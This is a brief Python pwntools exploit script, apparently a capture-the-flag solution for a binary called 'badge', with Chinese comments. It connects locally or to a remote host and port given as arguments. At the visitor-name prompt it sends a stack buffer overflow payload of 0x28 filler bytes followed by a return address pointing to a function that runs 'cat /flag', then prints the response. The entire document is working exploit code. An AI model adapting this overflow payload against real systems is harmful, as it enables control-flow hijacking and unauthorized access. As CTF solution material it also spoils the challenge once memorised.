#!/usr/bin/env python3
import sys

from pwn import *

context.arch = 'amd64'
p = remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process('./badge')

BACKDOOR = 0x401176        # system("cat /flag") 那段
OFFSET = 0x20 + 8          # buf[0x20] + saved rbp

p.recvuntil('请输入访客姓名：'.encode())
p.sendline(b'A' * OFFSET + p64(BACKDOOR))

print(p.recvall(timeout=3).decode(errors='replace'), end='')
